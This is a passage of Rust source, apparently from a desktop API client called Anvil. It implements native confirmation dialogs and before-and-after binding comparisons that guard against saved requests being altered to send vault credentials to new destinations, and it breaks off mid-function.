//! Native confirmation for persistence mutations that establish or alter a
//! vault-authority [`Binding`].
//!
//! `send_request`, `session_open` and `oauth_sign_in` check
//! [`crate::draft_authority`] when executing an unsaved draft (`spec: Some`),
//! and execute saved requests (`spec: None`) directly. Without gating
//! persistence mutations, a compromised renderer could create or edit a
//! saved request, workspace, folder, environment, TLS profile, proxy profile
//! or app defaults to attach or redirect vault credentials, or copy an
//! isolated imported request to workspace scope via `request_create`, and
//! then execute it with `spec: None`.
//!
//! Moving a request or a folder (`request_move`, `folder_move`) is checked
//! the same way: it changes the folders a request inherits variables, auth
//! and connection settings from. So are the other commands that change what
//! a saved request resolves without saving it: deleting the active
//! environment (`environment_delete`, which leaves the workspace with none),
//! isolating an imported collection from its workspace again
//! (`folder_set_workspace_scope` with `allow: false`, which drops the
//! workspace's variables, auth and environments from its requests), an
//! import into an existing workspace (`spec_import`, whose environments the
//! workspace's own requests can be sent with), and a reimport of an imported
//! source (`spec_reimport_apply`, `drift_reimport_apply`), which rewrites its
//! requests, folders, variables, auth, settings and environments from its
//! new source, whichever way that source reached the backend.
//!
//! Every persistence mutation checked here compares the workspace state
//! before and after the proposed write across every environment reachable by
//! each affected request. A save that neither establishes nor alters any
//! vault-backed authority binding proceeds without prompting. Any save that
//! does asks natively (`crate::presence::confirm`) and re-verifies the exact
//! confirmed binding delta under the desktop persistence lock and lock epoch
//! before committing.

use crate::commands::{R, e};
use crate::draft_authority::{
    Binding, Changes, Facts, MatchKey, ProxyBinding, TlsBinding, admin_origin, alone, carries_vault_authority, changes, has_no_url,
    names_a_secret, unshowable_refusal,
};
use crate::presence::{MOVED_MEANWHILE, Presence, Prompt, confirm, fenced, leaving_import, shown, shown_whole};
use crate::state::DesktopState;
use anvil_app::exec::refuse_linked_files;
use anvil_app::specs::{PreparedSpecImport, PreparedSpecReimport, ReimportOutcome, SpecImported};
use anvil_app::workspace::Move;
use anvil_app::{App, AppError};
use anvil_domain::Id;
use anvil_domain::auth::AuthConfig;
use anvil_domain::integration::{IntegrationKind, IntegrationProfile};
use anvil_domain::request::{Body, Protocol, RequestSpec};
use anvil_domain::secret::SensitiveValue;
use anvil_domain::settings::{AppSettings, LockPolicy, SettingsOverrides};
use anvil_domain::tls::{HostBinding, ProxyProfile, TlsProfile};
use anvil_domain::workspace::{Environment, Folder, RequestDefinition, Variable, Workspace};
use anvil_engine::context::{ExecutionContext, MemoryAttachments, MemorySecrets};
use anvil_engine::vars::{VarEntry, VarLayer};
use anvil_import::ReimportApproval;
use anvil_storage::{StoreError, kind};
use std::collections::{HashMap, HashSet};
use std::sync::Arc;

/// Returned when workspace state changed while a native confirmation dialog
/// was open so the save would now establish or alter a different binding.
pub(crate) const CHANGED_MEANWHILE: &str = "the workspace changed while you were asked; review the change and try again";

/// Maximum number of affected requests named individually in a scope-mutation
/// confirmation dialog (every destination is listed, see [`build_scope_plan`]).
const MAX_NAMED_REQUESTS: usize = 3;

/// Most distinct new or changed destinations one scope-mutation confirmation
/// lists; a change that would send vault-backed authority to more is refused
/// instead. Destinations a change keeps are counted, not listed.
const MAX_DESTINATIONS: usize = 12;

/// Most distinct change lines one scope-mutation confirmation shows (gateway
/// lookup lines aside); a change that would need more is refused instead.
const MAX_CHANGE_LINES: usize = 24;

async fn off<T: Send + 'static>(f: impl FnOnce() -> R<T> + Send + 'static) -> R<T> {
    tokio::task::spawn_blocking(f).await.map_err(|x| x.to_string())?
}

/// Which environment a context is evaluated under.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EnvChoice {
    /// `workspace.active_environment_id` (what `SendOptions { environment: None }` uses).
    Active,
    /// No environment at all (also what an environment that defines none of
    /// a request's variables resolves).
    None,
    /// Explicit `environment_id` passed by the caller (`SendOptions { environment: Some(id) }`).
    Explicit(Id),
}

/// Consistent in-memory snapshot of one workspace (and app defaults), used to
/// evaluate before/after contexts without writing to the store first.
#[derive(Clone)]
struct WorkspaceSnapshot {
    ws_id: Id,
    app_settings: AppSettings,
    workspace: Option<Workspace>,
    folders: Vec<Folder>,
    requests: Vec<RequestDefinition>,
    environments: Vec<Environment>,
    tls_profiles: Vec<TlsProfile>,
    proxy_profiles: Vec<ProxyProfile>,
    integrations: Vec<IntegrationProfile>,
    secrets: Arc<MemorySecrets>,
}

impl WorkspaceSnapshot {
    fn load(app: &App, ws_id: &Id) -> R<Self> {
        let ws = *ws_id;
        app.store
            .read_consistently(|r| {
                let app_settings: AppSettings = r.get(kind::APP_SETTINGS, &anvil_app::settings_id())?.unwrap_or_default();
                let workspace: Option<Workspace> = r.get(kind::WORKSPACE, &ws)?;
                let folders: Vec<Folder> = r.list(kind::FOLDER, Some(&ws))?;
                let mut requests: Vec<RequestDefinition> = r.list(kind::REQUEST, Some(&ws))?;
                requests.sort_by_key(|req| req.meta.id);
                let mut environments: Vec<Environment> = r.list(kind::ENVIRONMENT, Some(&ws))?;
                environments.sort_by_key(|env| env.meta.id);
                let tls_profiles: Vec<TlsProfile> = r.list(kind::TLS_PROFILE, Some(&ws))?;
                let proxy_profiles: Vec<ProxyProfile> = r.list(kind::PROXY_PROFILE, Some(&ws))?;
                let integrations: Vec<IntegrationProfile> = r.list(kind::INTEGRATION, Some(&ws))?;
                let ws_str = ws.to_string();
                let mut secret_map = HashMap::new();
                for rec in r.secrets()? {
                    if rec.workspace_id.as_deref() == Some(ws_str.as_str())
                        && let Ok(sid) = rec.id.parse::<Id>()
                    {
                        secret_map.insert(sid, rec.value);
                    }
                }
                Ok(WorkspaceSnapshot {
                    ws_id: ws,
                    app_settings,
                    workspace,
                    folders,
                    requests,
                    environments,
                    tls_profiles,
                    proxy_profiles,
                    integrations,
                    secrets: Arc::new(MemorySecrets(secret_map)),
                })
            })
            .map_err(|err| e(err.into()))
    }

    fn with_workspace(&self, ws: Workspace) -> Self {
        let mut next = self.clone();
        next.workspace = Some(ws);
        next
    }

    fn with_folder(&self, folder: Folder) -> Self {
        let mut next = self.clone();
        if let Some(existing) = next.folders.iter_mut().find(|f| f.meta.id == folder.meta.id) {
            *existing = folder;
        } else {
            next.folders.push(folder);
        }
        next
    }

    fn with_environment(&self, env: Environment) -> Self {
        let mut next = self.clone();
        if let Some(existing) = next.environments.iter_mut().find(|e| e.meta.id == env.meta.id) {
            *existing = env;
        } else {
            next.environments.push(env);
            next.environments.sort_by_key(|e| e.meta.id);
        }
        next
    }

    fn with_request(&self, request: RequestDefinition) -> Self {
        let mut next = self.clone();
        if let Some(existing) = next.requests.iter_mut().find(|r| r.meta.id == request.meta.id) {
            *existing = request;
        }
        next
    }

    /// This snapshot as applying a reimport leaves it ([`ReimportOutcome`]):
    /// its folders, requests and environments added, changed or deleted, the
    /// workspace's or the import root's own scope rewritten, and no deleted
    /// environment active any more.
    fn with_reimport(&self, out: &ReimportOutcome) -> Self {
        let mut next = self.clone();
        for f in &out.folders {
            match next.folders.iter_mut().find(|x| x.meta.id == f.meta.id) {
                Some(existing) => *existing = f.clone(),
                None => next.folders.push(f.clone()),
            }
        }
        for q in &out.requests {
            match next.requests.iter_mut().find(|x| x.meta.id == q.meta.id) {
                Some(existing) => *existing = q.clone(),
                None => next.requests.push(q.clone()),
            }
        }
        next.requests.retain(|q| !out.deleted_requests.contains(&q.meta.id));
        next.requests.sort_by_key(|q| q.meta.id);
        for env in &out.environments {
            match next.environments.iter_mut().find(|x| x.meta.id == env.meta.id) {
                Some(existing) => *existing = env.clone(),
                None => next.environments.push(env.clone()),
            }
        }
        next.environments.retain(|env| !out.deleted_environments.contains(&env.meta.id));
        next.environments.sort_by_key(|env| env.meta.id);
        if let Some(ws) = next.workspace.as_mut() {
            out.apply_to_workspace(ws);
        }
        if let Some(root) = out.root_folder_id
            && let Some(f) = next.folders.iter_mut().find(|f| f.meta.id == root)
        {
            out.apply_to_root(f);
        }
        next
    }

    /// Drop from `added` every binding (with its gateway lookup line) that a
    /// request of this snapshot carrying vault-backed authority already has
    /// under an environment it can be sent with: such a binding goes nowhere
    /// a saved request does not go already. Each saved context is built and
    /// compared once and not kept, so memory stays with `added`, and only
    /// with the added bindings that share its [`Binding::match_key`] (its
    /// origin, Host authority, transport and where its auth comes from, which
    /// matching bindings share). At most [`MAX_KNOWN_COMPARISONS`] comparisons
    /// are made, as this runs under the persistence lock: past them, the
    /// added bindings not yet found are kept, and asked about.
    fn drop_known(&self, added: &mut Vec<Affected>) {
        let mut by_key: HashMap<MatchKey, Vec<usize>> = HashMap::new();
        for (i, a) in added.iter().enumerate() {
            by_key.entry(a.after.0.match_key()).or_default().push(i);
        }
        let mut known = vec![false; added.len()];
        let (mut left, mut budget) = (added.len(), MAX_KNOWN_COMPARISONS);
        'saved: for req in &self.requests {
            for (choice, _, _) in self.reachable_envs(req.folder_id) {
                if left == 0 || budget == 0 {
                    break 'saved;
                }
                let Some(ctx) = self.build_context(Some(req.meta.id), req.folder_id, &req.spec, choice) else {
                    continue;
                };
                if !carries_vault_authority(&ctx) {
                    continue;
                }
                let binding = Binding::of(&ctx);
                let Some(same_key) = by_key.get_mut(&binding.match_key()) else {
                    continue;
                };
                let lookup = Facts::of(&ctx).lookup;
                same_key.retain(|&i| {
                    if budget == 0 {
                        return true;
                    }
                    budget -= 1;
                    let a = &added[i];
                    let matched = a.after.0.matches_under_scope_mutation(&binding) && a.after.1.lookup == lookup;
                    if matched {
                        known[i] = true;
                        left -= 1;
                    }
                    !matched
                });
            }
        }
        let mut known = known.into_iter();
        added.retain(|_| !known.next().unwrap_or(false));
    }

    /// The request `id` of this snapshot.
    fn request(&self, id: Id) -> Option<&RequestDefinition> {
        self.requests.binary_search_by_key(&id, |r| r.meta.id).ok().map(|i| &self.requests[i])
    }

    fn with_tls_profile(&self, profile: TlsProfile) -> Self {
        let mut next = self.clone();
        if let Some(existing) = next.tls_profiles.iter_mut().find(|p| p.id == profile.id) {
            *existing = profile;
        } else {
            next.tls_profiles.push(profile);
        }
        next
    }

    fn with_proxy_profile(&self, profile: ProxyProfile) -> Self {
        let mut next = self.clone();
        if let Some(existing) = next.proxy_profiles.iter_mut().find(|p| p.id == profile.id) {
            *existing = profile;
        } else {
            next.proxy_profiles.push(profile);
        }
        next
    }

    fn with_app_defaults(&self, defaults: SettingsOverrides) -> Self {
        let mut next = self.clone();
        next.app_settings.defaults = defaults;
        next
    }

    /// Root-to-leaf ancestor chain of `folder_id`, or `None` if broken/cyclic.
    fn folder_chain(&self, mut folder_id: Option<Id>) -> Option<Vec<&Folder>> {
        let mut chain = Vec::new();
        let mut seen = HashSet::new();
        while let Some(cur) = folder_id {
            if !seen.insert(cur) || chain.len() > 256 {
                return None;
            }
            let f = self.folders.iter().find(|f| f.meta.id == cur && f.workspace_id == self.ws_id)?;
            chain.push(f);
            folder_id = f.parent_id;
        }
        chain.reverse();
        Some(chain)
    }

    /// Whether `folder_id` sits inside `ancestor_id` (or equals it).
    fn has_ancestor(&self, folder_id: Option<Id>, ancestor_id: Id) -> bool {
        self.folder_chain(folder_id).is_some_and(|chain| chain.iter().any(|f| f.meta.id == ancestor_id))
    }

    /// Sealed import root governing `folder_id`, if any.
    fn sealed_root(&self, folder_id: Option<Id>) -> Option<&Folder> {
        let chain = self.folder_chain(folder_id)?;
        let root = chain.iter().rposition(|f| f.import_root)?;
        (!chain[root].use_workspace_scope).then_some(chain[root])
    }

    /// Whether `env_id` can be resolved by a request in `folder_id`.
    fn env_in_scope(&self, folder_id: Option<Id>, env_id: Id) -> bool {
        self.sealed_root(folder_id).is_none_or(|root| root.import_environment_ids.contains(&env_id))
    }

    /// Every environment choice under which a request in `folder_id` can be
    /// executed via `send_request` / `session_open` / `oauth_sign_in`: first
    /// the workspace's active environment (`EnvChoice::Active`), then, when
    /// there is one, no environment at all (`EnvChoice::None`), then every
    /// other in-scope environment in deterministic id order.
    ///
    /// "No environment" is always reachable: a request can be sent with an
    /// environment that defines none of the variables it uses (an existing
    /// one, or one saved later, which [`plan_environment_save`] compares with
    /// this choice), and under a sealed import root an explicit environment
    /// outside the root's own resolves none (see `App::build_context`). Each
    /// save therefore compares what a request resolves with no environment
    /// too, also where the active environment shadows the variable it edits.
    fn reachable_envs(&self, folder_id: Option<Id>) -> Vec<(EnvChoice, Option<Id>, Option<String>)> {
        let Some(ws) = self.workspace.as_ref() else {
            return Vec::new();
        };
        let active_id = ws
            .active_environment_id
            .filter(|eid| self.environments.iter().any(|e| e.meta.id == *eid && e.workspace_id == self.ws_id))
            .filter(|eid| self.env_in_scope(folder_id, *eid));
        let active_name = active_id.and_then(|eid| self.environments.iter().find(|e| e.meta.id == eid).map(|e| e.name.clone()));
        let mut out = vec![(EnvChoice::Active, active_id, active_name)];
        if active_id.is_some() {
            out.push((EnvChoice::None, None, None));
        }
        for env in &self.environments {
            if Some(env.meta.id) == active_id {
                continue;
            }
            if self.env_in_scope(folder_id, env.meta.id) {
                out.push((EnvChoice::Explicit(env.meta.id), Some(env.meta.id), Some(env.name.clone())));
            }
        }
        out
    }

    /// Mirror of `App::build_context_in` against this in-memory snapshot.
    fn build_context(
        &self,
        req_id: Option<Id>,
        folder_id: Option<Id>,
        spec: &RequestSpec,
        env_choice: EnvChoice,
    ) -> Option<ExecutionContext> {
        let ws = self.workspace.as_ref()?;
        let chain = self.folder_chain(folder_id)?;
        let root = chain.iter().rposition(|f| f.import_root);
        let sealed = root.filter(|&i| !chain[i].use_workspace_scope);
        let inner = &chain[sealed.unwrap_or(0)..];

        let mut settings_layers =
            vec![("app".to_string(), self.app_settings.defaults.clone()), ("workspace".to_string(), ws.settings.clone())];
        for f in &chain {
            settings_layers.push((format!("folder:{}", f.name), f.settings.clone()));
        }
        settings_layers.push(("request".into(), spec.settings.clone()));

        let owned = |auth: &AuthConfig, owner: Option<Id>| {
            let mut auth = auth.clone();
            if let Some(owner) = owner {
                auth.bind_token_cache(owner);
            }
            auth
        };
        let mut auth_layers = Vec::new();
        if sealed.is_none() {
            auth_layers.push(("workspace".to_string(), owned(&ws.auth, Some(ws.meta.id))));
        }
        for f in inner {
            auth_layers.push((format!("folder:{}", f.name), owned(&f.auth, Some(f.meta.id))));
        }
        auth_layers.push(("request".into(), owned(&spec.auth, req_id)));

        let mut var_layers = Vec::new();
        let push_layer = |layers: &mut Vec<VarLayer>, label: String, vars: &[Variable]| {
            let mut out = Vec::new();
            for v in vars.iter().filter(|v| v.enabled) {
                let value = match &v.value {
                    SensitiveValue::Template { value } => value.clone(),
                    SensitiveValue::Secret { secret } => match self.secrets.0.get(&secret.id) {
                        Some(val) => (**val).clone(),
                        None => format!("\u{0}missing-secret:{}\u{0}", secret.id),
                    },
                };
                out.push(VarEntry {
                    name: v.name.clone(),
                    value,
                    secret: v.secret || matches!(v.value, SensitiveValue::Secret { .. }),
                    literal: false,
                });
            }
            layers.push(VarLayer { label, vars: out });
        };

        if sealed.is_none() {
            push_layer(&mut var_layers, "workspace".into(), &ws.variables);
        }
        let (base, nested) = inner.split_at(root.map_or(0, |i| i + 1) - sealed.unwrap_or(0));
        for f in base {
            push_layer(&mut var_layers, format!("folder:{}", f.name), &f.variables);
        }
        let selected_env = match env_choice {
            EnvChoice::Active => ws.active_environment_id,
            EnvChoice::None => None,
            EnvChoice::Explicit(id) => Some(id),
        };
        let env_id = selected_env
            .filter(|eid| self.environments.iter().any(|e| e.meta.id == *eid && e.workspace_id == self.ws_id))
            .filter(|eid| sealed.is_none_or(|i| chain[i].import_environment_ids.contains(eid)));
        if let Some(eid) = env_id
            && let Some(env) = self.environments.iter().find(|e| e.meta.id == eid)
        {
            push_layer(&mut var_layers, format!("environment:{}", env.name), &env.variables);
        }
        for f in nested {
            push_layer(&mut var_layers, format!("folder:{}", f.name), &f.variables);
        }

        Some(ExecutionContext {
            workspace_id: Some(self.ws_id),
            request_id: req_id,
            revision_id: None,
            environment_id: env_id,
            spec: spec.clone(),
            settings_layers,
            auth_layers,
            var_layers,
            tls_profiles: self.tls_profiles.clone(),
            proxy_profiles: self.proxy_profiles.clone(),
            integrations: self.integrations.clone(),
            secrets: self.secrets.clone(),
            attachments: Arc::new(MemoryAttachments::default()),
            isolation: self.ws_id.to_string(),
            send_anyway: false,
            seed: None,
            redaction_names: self.app_settings.redaction_names.clone(),
            scope: sealed.map(|i| chain[i].meta.id),
            epoch: None,
            notes: vec![],
        })
    }
}

/// Whether `spec` is an unsent blank placeholder (as created when clicking
/// "New request" in the UI, or `request_create` with `spec: None`) carrying
/// no URL host, no explicit auth, no settings overrides, no headers, no
/// secrets and no protocol tunnel. Such a request cannot send credentials
/// anywhere; adding a URL or auth later via `request_save` or a draft send
/// still requires confirmation.
fn is_blank_placeholder(spec: &RequestSpec) -> bool {
    has_no_url(&spec.url)
        && spec.protocol == Protocol::Http
        && matches!(spec.auth, AuthConfig::Inherit | AuthConfig::None)
        && matches!(spec.body, Body::None)
        && spec.headers.is_empty()
        && spec.settings == SettingsOverrides::default()
        && spec.grpc.is_none()
        && spec.websocket.is_none()
        && spec.sse.is_none()
        && spec.tcp.is_none()
        && spec.udp.is_none()
        && spec.mcp.is_none()
        && spec.proxy_protocol.is_none()
        && serde_json::to_value(spec).is_ok_and(|v| !names_a_secret(&v))
}

fn has_oauth(auth: &AuthConfig) -> bool {
    !matches!(auth.oauth_profile(), Ok(None))
}

/// One `(workspace, request, environment)` binding change confirmed by the user.
#[derive(Debug, Clone, PartialEq, Eq)]
struct BindingDelta {
    ws_id: Id,
    req_id: Option<Id>,
    env_id: Option<Id>,
    before: Option<Binding>,
    after: Binding,
}

/// Exact set of binding changes confirmed by the user; re-checked under the
/// persistence lock before committing so a concurrent mutation cannot swap
/// what was confirmed.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ConfirmFingerprint(Vec<BindingDelta>);

struct ConfirmPlan {
    prompt: Prompt,
    fingerprint: ConfirmFingerprint,
}

enum Step<T> {
    Done(T),
    NeedsConfirm(ConfirmPlan),
}

/// Most binding comparisons one [`WorkspaceSnapshot::drop_known`] makes
/// under the persistence lock.
const MAX_KNOWN_COMPARISONS: usize = 100_000;

struct Affected {
    ws_id: Id,
    ws_name: String,
    req_id: Option<Id>,
    req_name: String,
    env_id: Option<Id>,
    env_name: Option<String>,
    before: Option<(Binding, Facts)>,
    after: (Binding, Facts),
}

impl Affected {
    fn key(&self) -> BindingDelta {
        BindingDelta {
            ws_id: self.ws_id,
            req_id: self.req_id,
            env_id: self.env_id,
            before: self.before.as_ref().map(|(b, _)| b.clone()),
            after: self.after.0.clone(),
        }
    }

    /// Whether this request is known to keep sending what it carries where it
    /// did before the change: it carried vault-backed authority before, and
    /// its destination is the same and known ([`Binding::keeps_destination_of`]).
    /// A request that newly carries authority goes somewhere new for it.
    fn keeps_destination(&self) -> bool {
        self.before.as_ref().is_some_and(|(before, before_facts)| {
            self.after.0.keeps_destination_of(before) && self.after.1.destination == before_facts.destination
        })
    }
}

/// The gateway lookup lines of every affected context that `lines` (built
/// from the first one) does not have yet: each environment can resolve the
/// destination to another gateway.
fn add_lookup_lines(affected: &[Affected], lines: &mut Vec<String>) {
    for item in affected {
        if let Some(line) = &item.after.1.lookup
            && !lines.contains(line)
        {
            lines.push(line.clone());
        }
    }
}

/// The connection setting past the limit the confirmation shows that the
/// question about `affected` would name ([`Facts::unshowable`]), in words.
/// Only what the change makes is confirmed: a setting it replaces is named
/// as too long to show, so a change can still shorten or remove one.
fn unshowable(affected: &[Affected]) -> Option<&str> {
    affected.iter().find_map(|item| item.after.1.unshowable.as_deref())
}

/// The destinations `moved` sends vault-backed authority to, each once in
/// the order first reached, with the contexts that go there, or `None` when
/// there are more than [`MAX_DESTINATIONS`]. Contexts whose shown
/// destination is the same but whose Host authority, MASQUE route or OAuth
/// endpoints differ are told apart, so each counts toward the limit; those
/// not known before sending share one entry per shown destination.
fn destination_groups<'a>(moved: &[&'a Affected]) -> Option<Vec<(String, Vec<&'a Affected>)>> {
    struct Group<'g> {
        text: &'g str,
        binding: &'g Binding,
        known: bool,
        members: Vec<&'g Affected>,
    }
    let mut groups: Vec<Group<'a>> = Vec::new();
    let mut by_text: HashMap<&'a str, Vec<usize>> = HashMap::new();
    for &item in moved {
        let binding = &item.after.0;
        let text = item.after.1.destination.as_str();
        let known = binding.destination_known();
        let same = by_text.entry(text).or_default();
        let found = same.iter().copied().find(|&g| {
            let group = &groups[g];
            if known { group.known && group.binding.same_destination(binding) } else { !group.known }
        });
        let at = match found {
            Some(at) => at,
            None => {
                if groups.len() == MAX_DESTINATIONS {
                    return None;
                }
                same.push(groups.len());
                groups.push(Group { text, binding, known, members: Vec::new() });
                groups.len() - 1
            }
        };
        groups[at].members.push(item);
    }
    let mut out = Vec::with_capacity(groups.len());
    for (i, group) in groups.into_iter().enumerate() {
        let first = by_text.get(group.text).and_then(|same| same.first()).copied();
        let label = if first == Some(i) {
            group.text.to_string()
        } else if group.known {
            format!("{}, with another Host, MASQUE route or OAuth endpoint", group.text)
        } else {
            format!("{}, with a Host, MASQUE route or OAuth endpoint not known before sending", group.text)
        };
        out.push((label, group.members));
    }
    Some(out)
}

/// The destinations `moved` sends vault-backed authority to
/// ([`destination_groups`]), each with the number of requests that go there.
fn new_destinations(moved: &[&Affected]) -> Option<Vec<(String, usize)>> {
    let groups = destination_groups(moved)?;
    let counted = groups.into_iter().map(|(label, members)| {
        let requests: HashSet<(Id, Option<Id>)> = members.iter().map(|item| (item.ws_id, item.req_id)).collect();
        (label, requests.len())
    });
    Some(counted.collect())
}

/// The change lines of every item of `affected`, `lead`'s first, each
/// distinct line once, and whether any of them establishes a difference
/// ([`Changes::differs`]); `None` past [`MAX_CHANGE_LINES`] distinct lines.
/// Proxy and TLS profile choices replace one another per layer, so one
/// change can alter how some requests connect and not others: every
/// request's lines are taken, so a connection change that keeps the
/// destination (a proxy, DNS override, TLS profile or redirect setting) is
/// named even when the lead's request does not have it. Only `lead` gives a
/// destination line, since the heading lists every new or changed
/// destination; gateway lookup lines are left to [`add_lookup_lines`].
fn scope_change_lines(lead: &Affected, affected: &[Affected]) -> Option<(Vec<String>, bool)> {
    let mut lines: Vec<String> = Vec::new();
    let mut differs = false;
    for (i, item) in std::iter::once(lead).chain(affected.iter()).enumerate() {
        let (item_lines, item_differs) = match &item.before {
            Some((before_b, before_f)) => {
                let Changes { lines, differs } = changes(&item.after.0, &item.after.1, before_b, before_f);
                (lines, differs)
            }
            None => (alone(&item.after.0, &item.after.1), true),
        };
        differs |= item_differs;
        for line in item_lines {
            let lookup = item.after.1.lookup.as_ref() == Some(&line);
            if lookup || (i > 0 && line.starts_with("Destination: ")) || lines.contains(&line) {
                continue;
            }
            if lines.len() == MAX_CHANGE_LINES {
                return None;
            }
            lines.push(line);
        }
    }
    Some((lines, differs))
}

/// `n` requests, in words.
fn requests_count(n: usize) -> String {
    if n == 1 { "1 request".into() } else { format!("{n} requests") }
}

/// The line naming the saved requests whose destination a change keeps.
fn kept_line(n: usize) -> String {
    if n == 1 { "1 saved request keeps its destination".into() } else { format!("{n} saved requests keep their destinations") }
}

/// The confirmation for a change to what saved requests resolve (`subject`
/// names it). It lists every destination the change would newly send
/// vault-backed authority to, or move it to, each once with the number of
/// requests that would go there (the fingerprint covers every affected
/// request), so a change that sends most requests somewhere expected cannot
/// hide one that goes elsewhere. Requests whose destination stays the same
/// (only their connection settings, auth or secret values change) are
/// counted in one line. What changes is said by the lines of every affected
/// request, each distinct line once ([`scope_change_lines`]), so a proxy,
/// DNS, TLS or redirect change that reaches only some of them is named. A
/// change that reaches more than [`MAX_DESTINATIONS`] new or changed
/// destinations, or needs more than [`MAX_CHANGE_LINES`] lines, is refused
/// rather than shown in part.
fn build_scope_plan(title: &'static str, subject: String, affected: Vec<Affected>) -> R<Option<ConfirmPlan>> {
    let Some(first) = affected.first() else {
        return Ok(None);
    };
    if let Some(what) = unshowable(&affected) {
        return Err(unshowable_refusal(&subject, what, "nothing was changed"));
    }
    let (kept, moved): (Vec<&Affected>, Vec<&Affected>) = affected.iter().partition(|item| item.keeps_destination());
    let Some(destinations) = new_destinations(&moved) else {
        return Err(format!(
            "{subject} would send credentials or secret values to more new or changed destinations than one confirmation lists ({MAX_DESTINATIONS}); nothing was changed. Make the change where it reaches fewer requests, for example on a folder rather than the whole workspace."
        ));
    };
    // A request that moves in one environment context is named with its
    // destination, not counted as kept.
    let moved_requests: HashSet<(Id, Option<Id>)> = moved.iter().map(|item| (item.ws_id, item.req_id)).collect();
    let kept_requests: HashSet<(Id, Option<Id>)> =
        kept.iter().map(|item| (item.ws_id, item.req_id)).filter(|r| !moved_requests.contains(r)).collect();
    // The change lines start with a request that moves, when one does.
    let lead = moved.first().copied().unwrap_or(first);
    let Some((mut lines, differs)) = scope_change_lines(lead, &affected) else {
        return Err(format!(
            "{subject} would change how credentials or secret values are sent in more different ways than one confirmation lists ({MAX_CHANGE_LINES}); nothing was changed. Make the change where it reaches fewer requests, for example on a folder rather than the whole workspace."
        ));
    };
    add_lookup_lines(&affected, &mut lines);
    let how = if differs { " differently" } else { ", and Anvil cannot confirm that they use them as before" };
    let mut seen_requests = HashSet::new();
    let mut named_requests = Vec::new();
    for item in &affected {
        if seen_requests.insert((item.ws_id, item.req_id)) {
            named_requests.push(format!("“{}”", shown(&item.req_name)));
        }
    }
    if named_requests.len() == 1 {
        lines.insert(0, format!("Affected request: {}", named_requests[0]));
    } else {
        let shown_list: Vec<_> = named_requests.iter().take(MAX_NAMED_REQUESTS).cloned().collect();
        let extra = named_requests.len().saturating_sub(MAX_NAMED_REQUESTS);
        let summary = if extra > 0 { format!("{}; and {extra} more", shown_list.join("; ")) } else { shown_list.join("; ") };
        lines.insert(0, format!("Affected requests ({}): {summary}", named_requests.len()));
    }
    if let Some(env_name) = &lead.env_name {
        lines.push(format!("Environment: “{}”", shown(env_name)));
    }
    let single = |item: &Affected| item.after.1.destination == first.after.1.destination;
    let heading = if destinations.len() <= 1 && affected.iter().all(single) {
        // One destination in all: named, whether or not it is new.
        format!("Destination: {}", first.after.1.destination)
    } else {
        let mut each: Vec<String> = destinations.iter().map(|(d, n)| format!("{d} ({})", requests_count(*n))).collect();
        match (each.is_empty(), kept_requests.len()) {
            (true, n) => format!("Destinations: unchanged ({})", kept_line(n)),
            (false, 0) => format!("Destinations ({}):\n• {}", each.len(), each.join("\n• ")),
            (false, n) => {
                let count = each.len();
                each.push(kept_line(n));
                format!("New or changed destinations ({count}):\n• {}", each.join("\n• "))
            }
        }
    };
    let message = format!(
        "{heading}\n\n{subject} would use credentials or secret values from the workspace “{}”{how}:\n• {}\n\nOnly continue if you made these changes yourself.",
        shown(&first.ws_name),
        lines.join("\n• "),
    );
    let fingerprint = ConfirmFingerprint(affected.iter().map(Affected::key).collect());
    Ok(Some(ConfirmPlan { prompt: Prompt { title, message, ok: "Save changes" }, fingerprint }))
}

/// The environments `members` are sent with, as a destination's line in a
/// request's question names them: at most [`MAX_NAMED_REQUESTS`], then how
/// many more.
fn sent_with(members: &[&Affected]) -> String {
    let mut names: Vec<String> = members
        .iter()
        .map(|item| match &item.env_name {
            Some(name) => format!("“{}”", shown(name)),
            None => "no environment".to_string(),
        })
        .collect();
    let extra = names.len().saturating_sub(MAX_NAMED_REQUESTS);
    names.truncate(MAX_NAMED_REQUESTS);
    let list = match (names.split_last(), extra) {
        (Some((last, rest)), 0) if !rest.is_empty() => format!("{} or {last}", rest.join(", ")),
        (_, 0) => names.join(", "),
        (_, n) => format!("{}, or {n} more", names.join(", ")),
    };
    format!("sent with {list}")
}

/// The line naming the environment contexts in which a request keeps its
/// destination.
fn kept_contexts_line(n: usize) -> String {
    if n == 1 { "1 environment context keeps its destination".into() } else { format!("{n} environment contexts keep their destinations") }
}

/// The confirmation for saving one request (`subject` names the save), new
/// or changed, built like [`build_scope_plan`]'s over the environment
/// contexts it can be sent with: the fingerprint covers every one, and a
/// saved request sent with any of them is not asked about again, so the
/// question lists every destination the request's credential would newly
/// reach or move to, each once with the environments it is sent there
/// with, and counts the contexts whose destination stays the same. What
/// changes is said by the lines of every context, each distinct line once
/// ([`scope_change_lines`]). A save that reaches more than
/// [`MAX_DESTINATIONS`] new or changed destinations, or needs more than
/// [`MAX_CHANGE_LINES`] lines, is refused rather than shown in part.
fn build_request_plan(
    title: &'static str,
    ok: &'static str,
    subject: String,
    who: &str,
    affected: Vec<Affected>,
) -> R<Option<ConfirmPlan>> {
    let Some(first) = affected.first() else {
        return Ok(None);
    };
    if let Some(what) = unshowable(&affected) {
        return Err(unshowable_refusal(&subject, what, "nothing was saved"));
    }
    let (kept, moved): (Vec<&Affected>, Vec<&Affected>) = affected.iter().partition(|item| item.keeps_destination());
    let Some(destinations) = destination_groups(&moved) else {
        return Err(format!(
            "{subject} would send credentials or secret values to more new or changed destinations across the workspace's environments than one confirmation lists ({MAX_DESTINATIONS}); nothing was saved. Give the request a destination that fewer environments change."
        ));
    };
    // The change lines start with a context that moves, when one does.
    let lead = moved.first().copied().unwrap_or(first);
    let Some((mut lines, differs)) = scope_change_lines(lead, &affected) else {
        return Err(format!(
            "{subject} would change how credentials or secret values are sent in more different ways across the workspace's environments than one confirmation lists ({MAX_CHANGE_LINES}); nothing was saved."
        ));
    };
    add_lookup_lines(&affected, &mut lines);
    if let Some(env_name) = &lead.env_name {
        lines.push(format!("Environment: “{}”", shown(env_name)));
    }
    if affected.len() > 1 {
        lines.push(format!("Applies across {} environment contexts in this workspace", affected.len()));
    }
    // A request that carried nothing before has no saved use to compare.
    let how = if affected.iter().all(|item| item.before.is_none()) {
        ""
    } else if differs {
        " differently"
    } else {
        ", and Anvil cannot confirm that it uses them as before"
    };
    let single = |item: &Affected| item.after.1.destination == first.after.1.destination;
    let heading = if destinations.len() <= 1 && affected.iter().all(single) {
        // One destination in all: named, whether or not it is new.
